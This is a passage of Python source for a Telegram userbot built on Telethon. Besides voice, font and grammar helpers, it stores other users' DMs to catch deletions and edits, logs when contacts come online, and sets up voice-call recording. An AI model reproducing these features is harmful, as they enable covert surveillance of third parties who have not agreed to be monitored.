#!/usr/bin/env python3
import asyncio
import contextlib
import json
import os
import re
import time
import random
import requests
import subprocess
import sys
from getpass import getpass
from typing import Dict, List, Set, Tuple, Optional
from aiohttp import web
from datetime import datetime, timedelta, timezone
from telethon.sessions import StringSession
from PIL import Image, ImageDraw, ImageFont
import textwrap

from telethon import TelegramClient, events, errors, functions
from telethon.tl import types
from telethon.tl.types import (
    PeerUser, UserStatusOnline, UserStatusOffline, UserStatusRecently,
    UserStatusLastWeek, UserStatusLastMonth
)

# ====== First Bot middleman workflow (YouTube + Instagram downloader) ======
try:
    from bot_workflow import start_bot_workflow
except Exception as _e:
    start_bot_workflow = None
    print(f"⚠️ first_bot workflow disabled: {_e}")

# ====== NEW: Grammar & Font Features ======
try:
    from deep_translator import GoogleTranslator
    from langdetect import detect, LangDetectException
except ImportError:
    print("⚠️ Installing required libraries for grammar and font features...")
    subprocess.run([sys.executable, "-m", "pip", "install", "-q", "deep-translator", "langdetect"])
    from deep_translator import GoogleTranslator
    from langdetect import detect, LangDetectException

# ====== NEW: Voice Call Recording Feature ======
try:
    from pytgcalls import PyTgCalls, StreamType
    from pytgcalls.types.input_stream import AudioPiped, AudioVideoPiped
    from pytgcalls.types.input_stream.quality import HighQualityAudio
    from pytgcalls.exceptions import GroupCallNotFound, AlreadyJoinedError
except ImportError:
    print("📞 Installing py-tgcalls for voice call recording...")
    subprocess.run([sys.executable, "-m", "pip", "install", "-U", "py-tgcalls"])
    try:
        from pytgcalls import PyTgCalls, StreamType
        from pytgcalls.types.input_stream import AudioPiped, AudioVideoPiped
        from pytgcalls.types.input_stream.quality import HighQualityAudio
        from pytgcalls.exceptions import GroupCallNotFound, AlreadyJoinedError
    except ImportError:
        print("⚠️ Warning: py-tgcalls not available. Voice call features will be disabled.")
        PyTgCalls = None

# ====== Persistent paths ======
BASE_DIR = os.path.join(os.getcwd(), "sessions")
os.makedirs(BASE_DIR, exist_ok=True)
SESSION_PATH = os.path.join(BASE_DIR, "main")       # Telethon will add .session
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")
APPROVED_PATH = os.path.join(BASE_DIR, "approved.json")
CUSTOM_MSGS_PATH = os.path.join(BASE_DIR, "custom_messages.json")
YTKEYS_PATH = os.path.join(BASE_DIR, "ytkeys.json")
PROFILE_VIEWERS_PATH = os.path.join(BASE_DIR, "profile_viewers.json")
REPORTS_LOG_PATH = os.path.join(BASE_DIR, "reports_log.json")
STARS_SETTINGS_PATH = os.path.join(BASE_DIR, "stars_settings.json")
STARS_PAID_USERS_PATH = os.path.join(BASE_DIR, "stars_paid_users.json")
DOWNLOADED_CONTENT_PATH = os.path.join(BASE_DIR, "downloaded_content.json")  # NEW
DEFAULT_VOICE_PATH = os.path.join(BASE_DIR, "default_voice.json")  # For /voice and /sho commands
INCOMING_MESSAGES_PATH = os.path.join(BASE_DIR, "incoming_messages.json")  # NEW: Message tracking
FORWARD_ALERTS_PATH = os.path.join(BASE_DIR, "forward_alerts.json")  # NEW: Forward detection tracking
USER_ONLINE_TIMES_PATH = os.path.join(BASE_DIR, "user_online_times.json")  # NEW: User online time tracking
DM_FORWARD_TRACKING_PATH = os.path.join(BASE_DIR, "dm_forward_tracking.json")  # NEW: DM forward tracking

# NEW: DM Message Monitor - Track, detect deletions, edits
DM_MESSAGE_HISTORY_PATH = os.path.join(BASE_DIR, "dm_message_history.json")  # Store all DM messages
DM_DELETION_WARNINGS_PATH = os.path.join(BASE_DIR, "dm_deletion_warnings.json")  # Track warning attempts
DM_BLOCKED_USERS_PATH = os.path.join(BASE_DIR, "dm_blocked_users.json")  # Users blocked for notification deletion

# NEW: Hosting Feature - Run Python scripts directly from userbot
HOSTED_SCRIPTS_DIR = os.path.join(BASE_DIR, "hosted_scripts")  # Store uploaded scripts
HOSTED_LOGS_DIR = os.path.join(BASE_DIR, "hosted_logs")  # Store script logs
os.makedirs(HOSTED_SCRIPTS_DIR, exist_ok=True)
os.makedirs(HOSTED_LOGS_DIR, exist_ok=True)

# NEW: Screenshot Feature - Take chat screenshots
SCREENSHOTS_PATH = os.path.join(BASE_DIR, "screenshots.json")  # Track screenshots for auto-deletion
SCREENSHOTS_DIR = os.path.join(BASE_DIR, "screenshots_temp")  # Temporary storage for images
os.makedirs(SCREENSHOTS_DIR, exist_ok=True)

# ====== NEW: Grammar & Font Features Paths ======
GRAMMAR_SETTINGS_PATH = os.path.join(BASE_DIR, "grammar_settings.json")  # Grammar mode settings
FONT_SETTINGS_PATH = os.path.join(BASE_DIR, "font_settings.json")  # Font style settings

# ====== NEW: Voice Call Recording Paths ======
VC_RECORDINGS_DIR = os.path.join(BASE_DIR, "vc_recordings")  # Store temporary VC recordings
VC_ACTIVE_SESSIONS_PATH = os.path.join(BASE_DIR, "vc_active_sessions.json")  # Track active VC sessions
os.makedirs(VC_RECORDINGS_DIR, exist_ok=True)

# ====== Settings ======
DELETE_COUNT = 100
FLOOD_SLEEP_THRESHOLD = 60
ANIM_STEP_DELAY = 0.8
DM_REPLY_COOLDOWN = 60           # 1 min per DM user for replies
GROUP_REPLY_COOLDOWN = 60        # 1 min per group/chat
ACTIVE_CHAT_WINDOW = 120         # suppress auto reply if active recently

FORCE_APPEAR_OFFLINE = False
OFFLINE_REFRESH_SECONDS = 180

# Auto unknown DM block toggle (default: ON)
AUTO_BLOCK_UNKNOWN_DMS = True

# NEW: Content cleanup time - 10 MINUTES
CONTENT_CLEANUP_MINUTES = 10

# NEW: DM Monitoring Settings
DM_MONITOR_INTERVAL = 30  # Check every 30 seconds for deleted messages
DM_HISTORY_CLEANUP_HOURS = 48  # Auto-delete history after 48 hours

# ====== Keep-alive settings for Render 24/7 ======
KEEPALIVE_ENABLED = os.getenv("KEEPALIVE_ENABLED", "true").lower() == "true"
KEEPALIVE_PORT = int(os.getenv("PORT", "8000"))  # Render assigns PORT env var
KEEPALIVE_INTERVAL = random.randint(20, 40)  # Random interval 20-40 seconds

# Auto-detect Render external URL
def get_render_url():
    """Auto-detect Render public URL"""
    # Check if running on Render platform
    if os.getenv("RENDER"):
        service_name = os.getenv("RENDER_SERVICE_NAME", "")
        if service_name:
            detected_url = f"https://{service_name}.onrender.com"
            print(f"🌍 Auto-detected Render URL: {detected_url}")
            return detected_url
    
    # Check if manually set
    manual_url = os.getenv("RENDER_EXTERNAL_URL", "")
    if manual_url:
        if not manual_url.startswith("http"):
            manual_url = f"https://{manual_url}"
        print(f"🌍 Using manual URL: {manual_url}")
        return manual_url
    
    # Fallback to localhost for local testing
    fallback_url = f"http://localhost:{KEEPALIVE_PORT}"
    print(f"🏠 Using localhost URL: {fallback_url}")
    return fallback_url

RENDER_EXTERNAL_URL = get_render_url()

# Global keep-alive state
keepalive_stats = {
    "bot_active": False,
    "started_at": None,
    "last_ping": None,
    "ping_count": 0,
    "self_ping_count": 0
}

# YouTube downloader config
OWNER_USERNAME = "BioBhaiya"           # soft fallback for /key
YTDL_BOT = "BotYouTubeDownloadBot"     # downloader bot

# Instagram downloader config
INSTAGRAM_BOT = "instagramersbot"      # Instagram downloader bot

# ====== TikTok TTS API Config ======
TIKTOK_TTS_API = "https://tiktok-tts-ivory.vercel.app"

# Voice selection tracking
voice_selection_sessions = {}  # {user_id: {"text": str, "waiting": bool, "voice_map": dict}}
# Language selection tracking
language_selection_sessions = {}  # {user_id: {"waiting": bool, "voices_list": list}}

# ====== Productivity Mode (PRO Mode) ======
productivity_mode = {
    "active": False,
    "start_time": None,
    "end_time": None,
    "duration_minutes": 0,
    "notified": False,
    "timer_task": None
}

# ====== Hosting Feature - Script Management ======
hosted_scripts = {}  # {script_name: {process, file_path, start_time, log_file, user_id}}
hosting_waiting_for_file = {}  # {user_id: True/False} - Track if user is uploading file

# ====== Visual helpers ======
RED = "🟥"; YELLOW = "🟨"; GREEN = "🟩"; CHECK = "✅"

def progress_bar(pct: int, width: int = 20) -> str:
    blocks = int((pct / 100) * width)
    return "█" * blocks + "░" * (width - blocks)

def progress_frame(label: str, pct: int) -> str:
    color = RED if pct < 34 else (YELLOW if pct < 67 else GREEN)
    return f"{color} {label}… {pct}%\n{progress_bar(pct)}"

def status_check_frame(pct: int) -> str:
    color = RED if pct < 50 else (YELLOW if pct < 100 else GREEN)
    return f"{color} Please wait, checking user status… {pct}%\n{progress_bar(pct, width=12)}"

def offline_reply_text() -> str:
    return ("🟥🟨🟩 **User is offline right now.**\n"
            "⏳ **Please wait for them to come online.**\n"
            "🙏 **Thank you for your patience.**")

def online_reply_text() -> str:
    return ("🟢 **User appears online.**\n"
            "💬 **Please wait for a response shortly.**\n"
            "🙏 **Thank you for waiting.**")

DM_DENY_TEXT = (
    "🚫 **DM restricted.** Only approved users can message here.\n"
    "🙏 Please ask for approval in a group or wait for a response."
)

# ====== Default Voice Management ======
def load_default_voice():
    """Load default voice setting. Default is 4 (English US Male 2)"""
    default_data = load_json(DEFAULT_VOICE_PATH, {"sequence": 4, "voice_id": None, "language": "English US"})
    return default_data

def save_default_voice(sequence: int, voice_id: str, language: str):
    """Save default voice setting"""
    data = {
        "sequence": sequence,
        "voice_id": voice_id,
        "language": language
    }
    save_json(DEFAULT_VOICE_PATH, data)

# ====== NEW: Incoming Message Tracking ======
def load_incoming_messages():
    """Load tracked incoming messages"""
    return load_json(INCOMING_MESSAGES_PATH, [])

def save_incoming_messages(messages):
    """Save tracked incoming messages"""
    save_json(INCOMING_MESSAGES_PATH, messages)

def add_incoming_message(user_id: int, username: str, first_name: str, last_name: str, 
                        message_text: str, message_id: int, chat_id: int, has_media: bool = False):
    """Track incoming message for forwarding"""
    messages = load_incoming_messages()
    
    # Create message entry
    message_entry = {
        "user_id": user_id,
        "username": username or "No username",
        "first_name": first_name or "",
        "last_name": last_name or "",
        "message_text": message_text or "",
        "message_id": message_id,
        "chat_id": chat_id,
        "has_media": has_media,
        "timestamp": time.time(),
        "formatted_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    }
    
    messages.append(message_entry)
    
    # Keep only last 500 messages to prevent file growing too large
    if len(messages) > 500:
        messages = messages[-500:]
    
    save_incoming_messages(messages)
    return message_entry


# ====== NEW: Forward Alerts Tracking ======
def load_forward_alerts():
    """Load forward alert history"""
    return load_json(FORWARD_ALERTS_PATH, [])

def save_forward_alerts(alerts):
    """Save forward alert history"""
    save_json(FORWARD_ALERTS_PATH, alerts)

def add_forward_alert(forwarder_id: int, forwarder_username: str, forwarder_name: str,
                     from_chat_id: int, to_chat_id: int, to_chat_title: str, message_text: str):
    """Log a forward alert"""
    alerts = load_forward_alerts()
    
    alert_entry = {
        "forwarder_id": forwarder_id,
        "forwarder_username": forwarder_username or "No username",
        "forwarder_name": forwarder_name or "Unknown",
        "from_chat_id": from_chat_id,
        "to_chat_id": to_chat_id,
        "to_chat_title": to_chat_title or "Unknown Chat",
        "message_preview": message_text[:100] if message_text else "[Media/No text]",
        "timestamp": time.time(),
        "formatted_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    }
    
    alerts.append(alert_entry)
    
    # Keep only last 200 alerts
    if len(alerts) > 200:
        alerts = alerts[-200:]
    
    save_forward_alerts(alerts)
    return alert_entry


# ====== NEW: DM Message Monitoring System ======
def load_dm_message_history():
    """Load DM message history for monitoring deletions and edits"""
    return load_json(DM_MESSAGE_HISTORY_PATH, {})

def save_dm_message_history(history):
    """Save DM message history"""
    save_json(DM_MESSAGE_HISTORY_PATH, history)

def load_dm_deletion_warnings():
    """Load deletion warning attempts"""
    return load_json(DM_DELETION_WARNINGS_PATH, {})

def save_dm_deletion_warnings(warnings):
    """Save deletion warning attempts"""
    save_json(DM_DELETION_WARNINGS_PATH, warnings)

def load_dm_blocked_users():
    """Load users blocked for notification deletion"""
    return load_json(DM_BLOCKED_USERS_PATH, [])

def save_dm_blocked_users(blocked_users):
    """Save blocked users list"""
    save_json(DM_BLOCKED_USERS_PATH, blocked_users)

def track_dm_message(user_id: int, username: str, first_name: str, last_name: str,
                     message_id: int, message_text: str, has_media: bool = False):
    """
    Track incoming DM message for deletion/edit detection
    Stores: user info, message ID, text, timestamp
    """
    history = load_dm_message_history()
    
    # Create user key
    user_key = str(user_id)
    
    # Initialize user entry if not exists
    if user_key not in history:
        history[user_key] = {
            "user_id": user_id,
            "username": username or "No username",
            "first_name": first_name or "",
            "last_name": last_name or "",
            "messages": []
        }
    
    # Add message to history
    message_entry = {
        "message_id": message_id,
        "text": message_text or "[Media/No text]",
        "has_media": has_media,
        "timestamp": time.time(),
        "formatted_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime()),
        "checked": True  # Mark as existing
    }
    
    history[user_key]["messages"].append(message_entry)
    
    # Update user info (in case username/name changed)
    history[user_key]["username"] = username or "No username"
    history[user_key]["first_name"] = first_name or ""
    history[user_key]["last_name"] = last_name or ""
    
    save_dm_message_history(history)
    return message_entry

def is_user_blocked_from_dm(user_id: int) -> bool:
    """Check if user is blocked from DM for notification deletion"""
    blocked_users = load_dm_blocked_users()
    return user_id in blocked_users

def block_user_from_dm(user_id: int):
    """Block user from DM for notification deletion attempts"""
    blocked_users = load_dm_blocked_users()
    if user_id not in blocked_users:
        blocked_users.append(user_id)
        save_dm_blocked_users(blocked_users)


# ====== NEW: User Online Time Tracking ======
def load_user_online_times():
    """Load user online time tracking data"""
    return load_json(USER_ONLINE_TIMES_PATH, {})

def save_user_online_times(times_data):
    """Save user online time tracking data"""
    save_json(USER_ONLINE_TIMES_PATH, times_data)

def add_user_online_time(user_id: int, username: str, first_name: str, last_name: str):
    """Log when a user comes online"""
    times_data = load_user_online_times()
    
    user_id_str = str(user_id)
    current_time = time.time()
    
    # Initialize user data if not exists
    if user_id_str not in times_data:
        times_data[user_id_str] = {
            "user_id": user_id,
            "username": username or "No username",
            "first_name": first_name or "",
            "last_name": last_name or "",
            "online_times": []
        }
    
    # Update user info (in case username/name changed)
    times_data[user_id_str]["username"] = username or "No username"
    times_data[user_id_str]["first_name"] = first_name or ""
    times_data[user_id_str]["last_name"] = last_name or ""
    
    # Check if last online time is within 5 minutes (avoid spam)
    if times_data[user_id_str]["online_times"]:
        last_time = times_data[user_id_str]["online_times"][-1]["timestamp"]
        if current_time - last_time < 300:  # 5 minutes
            return
    
    # Add new online time
    online_entry = {
        "timestamp": current_time,
        "formatted_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime()),
        "date": time.strftime("%Y-%m-%d", time.localtime()),
        "time": time.strftime("%H:%M:%S", time.localtime())
    }
    
    times_data[user_id_str]["online_times"].append(online_entry)
    
    # Keep only last 100 online times per user
    if len(times_data[user_id_str]["online_times"]) > 100:
        times_data[user_id_str]["online_times"] = times_data[user_id_str]["online_times"][-100:]
    
    save_user_online_times(times_data)


# ====== NEW: DM Forward Tracking Functions ======
def load_dm_forward_tracking():
    """Load DM forward tracking data"""
    return load_json(DM_FORWARD_TRACKING_PATH, {"tracked_users": []})

def save_dm_forward_tracking(tracking_data):
    """Save DM forward tracking data"""
    save_json(DM_FORWARD_TRACKING_PATH, tracking_data)

def add_dm_tracking(user_id: int, username: str, first_name: str, last_name: str):
    """Add a user to DM forward tracking"""
    tracking_data = load_dm_forward_tracking()
    
    user_id_str = str(user_id)
    
    # Check if already tracked
    for user in tracking_data["tracked_users"]:
        if str(user["user_id"]) == user_id_str:
            # Update user info
            user["username"] = username or "No username"
            user["first_name"] = first_name or ""
            user["last_name"] = last_name or ""
            user["added_time"] = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
            save_dm_forward_tracking(tracking_data)
            return False  # Already existed
    
    # Add new tracking
    tracking_data["tracked_users"].append({
        "user_id": user_id,
        "username": username or "No username",
        "first_name": first_name or "",
        "last_name": last_name or "",
        "added_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
    })
    
    save_dm_forward_tracking(tracking_data)
    return True  # Newly added

def remove_all_dm_tracking():
    """Remove all DM forward tracking"""
    tracking_data = {"tracked_users": []}
    save_dm_forward_tracking(tracking_data)
    return True

def is_dm_tracked(user_id: int) -> bool:
    """Check if a user's DMs are being tracked"""
    tracking_data = load_dm_forward_tracking()
    user_id_str = str(user_id)
    
    for user in tracking_data["tracked_users"]:
        if str(user["user_id"]) == user_id_str:
            return True
    return False

def get_all_tracked_users():
    """Get list of all tracked users"""
    tracking_data = load_dm_forward_tracking()
    return tracking_data["tracked_users"]



# ====== GRAMMAR CORRECTION FEATURE ======
def load_grammar_settings():
    """Load grammar correction settings"""
    return load_json(GRAMMAR_SETTINGS_PATH, {
        "enabled": False,
        "mode": "off"  # off, on (delete+resend), edit (silent edit)
    })

def save_grammar_settings(settings):
    """Save grammar correction settings"""
    save_json(GRAMMAR_SETTINGS_PATH, settings)

def detect_language(text: str) -> str:
    """Detect language of text"""
    try:
        lang = detect(text)
        return lang
    except LangDetectException:
        return "unknown"

def correct_grammar(text: str) -> str:
    """
    Correct grammar and translate to English
    - Detects Hindi/wrong English
    - Translates to grammatically correct English
    """
    try:
        # Detect language
        lang = detect_language(text)
        
        # If already English, just return (GoogleTranslator will handle grammar)
        # If Hindi or other language, translate to English
        if lang == "hi":  # Hindi
            translator = GoogleTranslator(source='hi', target='en')
            corrected = translator.translate(text)
        elif lang == "en":  # English - translate to itself for grammar correction
            translator = GoogleTranslator(source='en', target='en')
            corrected = translator.translate(text)
        else:  # Other languages - translate to English
            translator = GoogleTranslator(source='auto', target='en')
            corrected = translator.translate(text)
        
        return corrected if corrected else text
    except Exception as e:
        print(f"Grammar correction error: {e}")
        return text


# ====== FONT STYLING FEATURE ======
# Unicode font mappings
FONT_STYLES = {
    "bold": {
        "name": "Bold",
        "map": {
            'a': '𝗮', 'b': '𝗯', 'c': '𝗰', 'd': '𝗱', 'e': '𝗲', 'f': '𝗳', 'g': '𝗴', 'h': '𝗵', 'i': '𝗶', 'j': '𝗷',
            'k': '𝗸', 'l': '𝗹', 'm': '𝗺', 'n': '𝗻', 'o': '𝗼', 'p': '𝗽', 'q': '𝗾', 'r': '𝗿', 's': '𝘀', 't': '𝘁',
            'u': '𝘂', 'v': '𝘃', 'w': '𝘄', 'x': '𝘅', 'y': '𝘆', 'z': '𝘇',
            'A': '𝗔', 'B': '𝗕', 'C': '𝗖', 'D': '𝗗', 'E': '𝗘', 'F': '𝗙', 'G': '𝗚', 'H': '𝗛', 'I': '𝗜', 'J': '𝗝',
            'K': '𝗞', 'L': '𝗟', 'M': '𝗠', 'N': '𝗡', 'O': '𝗢', 'P': '𝗣', 'Q': '𝗤', 'R': '𝗥', 'S': '𝗦', 'T': '𝗧',
            'U': '𝗨', 'V': '𝗩', 'W': '𝗪', 'X': '𝗫', 'Y': '𝗬', 'Z': '𝗭',
            '0': '𝟬', '1': '𝟭', '2': '𝟮', '3': '𝟯', '4': '𝟰', '5': '𝟱', '6': '𝟲', '7': '𝟳', '8': '𝟴', '9': '𝟵'
        }
    },
    "italic": {
        "name": "Italic",
        "map": {
            'a': '𝘢', 'b': '𝘣', 'c': '𝘤', 'd': '𝘥', 'e': '𝘦', 'f': '𝘧', 'g': '𝘨', 'h': '𝘩', 'i': '𝘪', 'j': '𝘫',
            'k': '𝘬', 'l': '𝘭', 'm': '𝘮', 'n': '𝘯', 'o': '𝘰', 'p': '𝘱', 'q': '𝘲', 'r': '𝘳', 's': '𝘴', 't': '𝘵',
            'u': '𝘶', 'v': '𝘷', 'w': '𝘸', 'x': '𝘹', 'y': '𝘺', 'z': '𝘻',
            'A': '𝘈', 'B': '𝘉', 'C': '𝘊', 'D': '𝘋', 'E': '𝘌', 'F': '𝘍', 'G': '𝘎', 'H': '𝘏', 'I': '𝘐', 'J': '𝘑',
            'K': '𝘒', 'L': '𝘓', 'M': '𝘔', 'N': '𝘕', 'O': '𝘖', 'P': '𝘗', 'Q': '𝘘', 'R': '𝘙', 'S': '𝘚', 'T': '𝘛',
            'U': '𝘜', 'V': '𝘝', 'W': '𝘞', 'X': '𝘟', 'Y': '𝘠', 'Z': '𝘡'
        }
    },
    "bolditalic": {
        "name": "Bold Italic",
        "map": {
            'a': '𝙖', 'b': '𝙗', 'c': '𝙘', 'd': '𝙙', 'e': '𝙚', 'f': '𝙛', 'g': '𝙜', 'h': '𝙝', 'i': '𝙞', 'j': '𝙟',
            'k': '𝙠', 'l': '𝙡', 'm': '𝙢', 'n': '𝙣', 'o': '𝙤', 'p': '𝙥', 'q': '𝙦', 'r': '𝙧', 's': '𝙨', 't': '𝙩',
            'u': '𝙪', 'v': '𝙫', 'w': '𝙬', 'x': '𝙭', 'y': '𝙮', 'z': '𝙯',
            'A': '𝘼', 'B': '𝘽', 'C': '𝘾', 'D': '𝘿', 'E': '𝙀', 'F': '𝙁', 'G': '𝙂', 'H': '𝙃', 'I': '𝙄', 'J': '𝙅',
            'K': '𝙆', 'L': '𝙇', 'M': '𝙈', 'N': '𝙉', 'O': '𝙊', 'P': '𝙋', 'Q': '𝙌', 'R': '𝙍', 'S': '𝙎', 'T': '𝙏',
            'U': '𝙐', 'V': '𝙑', 'W': '𝙒', 'X': '𝙓', 'Y': '𝙔', 'Z': '𝙕'
        }
    },
    "monospace": {
        "name": "Monospace",
        "map": {
            'a': '𝚊', 'b': '𝚋', 'c': '𝚌', 'd': '𝚍', 'e': '𝚎', 'f': '𝚏', 'g': '𝚐', 'h': '𝚑', 'i': '𝚒', 'j': '𝚓',
            'k': '𝚔', 'l': '𝚕', 'm': '𝚖', 'n': '𝚗', 'o': '𝚘', 'p': '𝚙', 'q': '𝚚', 'r': '𝚛', 's': '𝚜', 't': '𝚝',
            'u': '𝚞', 'v': '𝚟', 'w': '𝚠', 'x': '𝚡', 'y': '𝚢', 'z': '𝚣',
            'A': '𝙰', 'B': '𝙱', 'C': '𝙲', 'D': '𝙳', 'E': '𝙴', 'F': '𝙵', 'G': '𝙶', 'H': '𝙷', 'I': '𝙸', 'J': '𝙹',
            'K': '𝙺', 'L': '𝙻', 'M': '𝙼', 'N': '𝙽', 'O': '𝙾', 'P': '𝙿', 'Q': '𝚀', 'R': '𝚁', 'S': '𝚂', 'T': '𝚃',
            'U': '𝚄', 'V': '𝚅', 'W': '𝚆', 'X': '𝚇', 'Y': '𝚈', 'Z': '𝚉',
            '0': '𝟶', '1': '𝟷', '2': '𝟸', '3': '𝟹', '4': '𝟺', '5': '𝟻', '6': '𝟼', '7': '𝟽', '8': '𝟾', '9': '𝟿'
        }
    },
    "script": {
        "name": "Script (Cursive)",
        "map": {
            'a': '𝒶', 'b': '𝒷', 'c': '𝒸', 'd': '𝒹', 'e': '𝑒', 'f': '𝒻', 'g': '𝑔', 'h': '𝒽', 'i': '𝒾', 'j': '𝒿',
            'k': '𝓀', 'l': '𝓁', 'm': '𝓂', 'n': '𝓃', 'o': '𝑜', 'p': '𝓅', 'q': '𝓆', 'r': '𝓇', 's': '𝓈', 't': '𝓉',
            'u': '𝓊', 'v': '𝓋', 'w': '𝓌', 'x': '𝓍', 'y': '𝓎', 'z': '𝓏',
            'A': '𝒜', 'B': '𝐵', 'C': '𝒞', 'D': '𝒟', 'E': '𝐸', 'F': '𝐹', 'G': '𝒢', 'H': '𝐻', 'I': '𝐼', 'J': '𝒥',
            'K': '𝒦', 'L': '𝐿', 'M': '𝑀', 'N': '𝒩', 'O': '𝒪', 'P': '𝒫', 'Q': '𝒬', 'R': '𝑅', 'S': '𝒮', 'T': '𝒯',
            'U': '𝒰', 'V': '𝒱', 'W': '𝒲', 'X': '𝒳', 'Y': '𝒴', 'Z': '𝒵'
        }
    },
    "double": {
        "name": "Double Struck",
        "map": {
            'a': '𝕒', 'b': '𝕓', 'c': '𝕔', 'd': '𝕕', 'e': '𝕖', 'f': '𝕗', 'g': '𝕘', 'h': '𝕙', 'i': '𝕚', 'j': '𝕛',
            'k': '𝕜', 'l': '𝕝', 'm': '𝕞', 'n': '𝕟', 'o': '𝕠', 'p': '𝕡', 'q': '𝕢', 'r': '𝕣', 's': '𝕤', 't': '𝕥',
            'u': '𝕦', 'v': '𝕧', 'w': '𝕨', 'x': '𝕩', 'y': '𝕪', 'z': '𝕫',
            'A': '𝔸', 'B': '𝔹', 'C': 'ℂ', 'D': '𝔻', 'E': '𝔼', 'F': '𝔽', 'G': '𝔾', 'H': 'ℍ', 'I': '𝕀', 'J': '𝕁',
            'K': '𝕂', 'L': '𝕃', 'M': '𝕄', 'N': 'ℕ', 'O': '𝕆', 'P': 'ℙ', 'Q': 'ℚ', 'R': 'ℝ', 'S': '𝕊', 'T': '𝕋',
            'U': '𝕌', 'V': '𝕍', 'W': '𝕎', 'X': '𝕏', 'Y': '𝕐', 'Z': 'ℤ',
            '0': '𝟘', '1': '𝟙', '2': '𝟚', '3': '𝟛', '4': '𝟜', '5': '𝟝', '6': '𝟞', '7': '𝟟', '8': '𝟠', '9': '𝟡'
        }
    },
    "circled": {
        "name": "Circled",
        "map": {
            'a': 'ⓐ', 'b': 'ⓑ', 'c': 'ⓒ', 'd': 'ⓓ', 'e': 'ⓔ', 'f': 'ⓕ', 'g': 'ⓖ', 'h': 'ⓗ', 'i': 'ⓘ', 'j': 'ⓙ',
            'k': 'ⓚ', 'l': 'ⓛ', 'm': 'ⓜ', 'n': 'ⓝ', 'o': 'ⓞ', 'p': 'ⓟ', 'q': 'ⓠ', 'r': 'ⓡ', 's': 'ⓢ', 't': 'ⓣ',
            'u': 'ⓤ', 'v': 'ⓥ', 'w': 'ⓦ', 'x': 'ⓧ', 'y': 'ⓨ', 'z': 'ⓩ',
            'A': 'Ⓐ', 'B': 'Ⓑ', 'C': 'Ⓒ', 'D': 'Ⓓ', 'E': 'Ⓔ', 'F': 'Ⓕ', 'G': 'Ⓖ', 'H': 'Ⓗ', 'I': 'Ⓘ', 'J': 'Ⓙ',
            'K': 'Ⓚ', 'L': 'Ⓛ', 'M': 'Ⓜ', 'N': 'Ⓝ', 'O': 'Ⓞ', 'P': 'Ⓟ', 'Q': 'Ⓠ', 'R': 'Ⓡ', 'S': 'Ⓢ', 'T': 'Ⓣ',
            'U': 'Ⓤ', 'V': 'Ⓥ', 'W': 'Ⓦ', 'X': 'Ⓧ', 'Y': 'Ⓨ', 'Z': 'Ⓩ',
            '0': '⓪', '1': '①', '2': '②', '3': '③', '4': '④', '5': '⑤', '6': '⑥', '7': '⑦', '8': '⑧', '9': '⑨'
        }
    },
    "squared": {
        "name": "Squared",
        "map": {
            'a': '🄰', 'b': '🄱', 'c': '🄲', 'd': '🄳', 'e': '🄴', 'f': '🄵', 'g': '🄶', 'h': '🄷', 'i': '🄸', 'j': '🄹',
            'k': '🄺', 'l': '🄻', 'm': '🄼', 'n': '🄽', 'o': '🄾', 'p': '🄿', 'q': '🅀', 'r': '🅁', 's': '🅂', 't': '🅃',
            'u': '🅄', 'v': '🅅', 'w': '🅆', 'x': '🅇', 'y': '🅈', 'z': '🅉',
            'A': '🄰', 'B': '🄱', 'C': '🄲', 'D': '🄳', 'E': '🄴', 'F': '🄵', 'G': '🄶', 'H': '🄷', 'I': '🄸', 'J': '🄹',
            'K': '🄺', 'L': '🄻', 'M': '🄼', 'N': '🄽', 'O': '🄾', 'P': '🄿', 'Q': '🅀', 'R': '🅁', 'S': '🅂', 'T': '🅃',
            'U': '🅄', 'V': '🅅', 'W': '🅆', 'X': '🅇', 'Y': '🅈', 'Z': '🅉'
        }
    }
}

def load_font_settings():
    """Load font style settings"""
    return load_json(FONT_SETTINGS_PATH, {
        "enabled": False,
        "style": None
    })

def save_font_settings(settings):
    """Save font style settings"""
    save_json(FONT_SETTINGS_PATH, settings)

def apply_font_style(text: str, style_name: str) -> str:
    """Apply Unicode font style to text"""
    if style_name not in FONT_STYLES:
        return text
    
    font_map = FONT_STYLES[style_name]["map"]
    result = ""
    
    for char in text:
        result += font_map.get(char, char)
    
    return result

def get_font_styles_list() -> str:
    """Get formatted list of available font styles"""
    styles_list = "📝 **Available Font Styles:**\n\n"
    
    for key, style_data in FONT_STYLES.items():
        sample_text = apply_font_style("Hello 123", key)
        styles_list += f"• **{key}** - {style_data['name']}\n"
        styles_list += f"  Example: {sample_text}\n\n"
    
    styles_list += "\n💡 **Usage:** `/font On <style_name>`\n"
    styles_list += "Example: `/font On bold`"
    
    return styles_list


# ====== VOICE CALL RECORDING FUNCTIONS ======

# Global voice call session tracking
vc_active_sessions = {}  # {chat_id: {"recording": bool, "file_path": str, "start_time": float, "chat_title": str}}

def load_vc_sessions():
    """Load active voice call sessions"""
    return load_json(VC_ACTIVE_SESSIONS_PATH, {})

def save_vc_sessions(sessions):
    """Save active voice call sessions"""
    save_json(VC_ACTIVE_SESSIONS_PATH, sessions)

def add_vc_session(chat_id: int, chat_title: str, file_path: str = None):
    """Track a new VC session"""
    global vc_active_sessions
    vc_active_sessions[str(chat_id)] = {
        "recording": False,
        "file_path": file_path,
        "start_time": time.time(),
        "chat_title": chat_title,
        "joined": True
    }
    save_vc_sessions(vc_active_sessions)

def get_vc_session(chat_id: int):
    """Get VC session info"""
    return vc_active_sessions.get(str(chat_id))

def update_vc_recording(chat_id: int, recording: bool, file_path: str = None):
    """Update VC recording status"""
    global vc_active_sessions
    session_key = str(chat_id)
    if session_key in vc_active_sessions:
        vc_active_sessions[session_key]["recording"] = recording
        if file_path:
            vc_active_sessions[session_key]["file_path"] = file_path
        save_vc_sessions(vc_active_sessions)

def remove_vc_session(chat_id: int):
    """Remove VC session"""
    global vc_active_sessions
    session_key = str(chat_id)
    if session_key in vc_active_sessions:
        del vc_active_sessions[session_key]
        save_vc_sessions(vc_active_sessions)

async def parse_group_link(link: str):
    """
    Parse group/channel link and return entity
    Supports:
    - t.me/groupname
    - t.me/c/1234567890/123 (private groups)
    - @groupname
    - Direct chat ID
    """
    link = link.strip()
    
    # If it's a direct mention (@groupname)
    if link.startswith('@'):
        return link
    
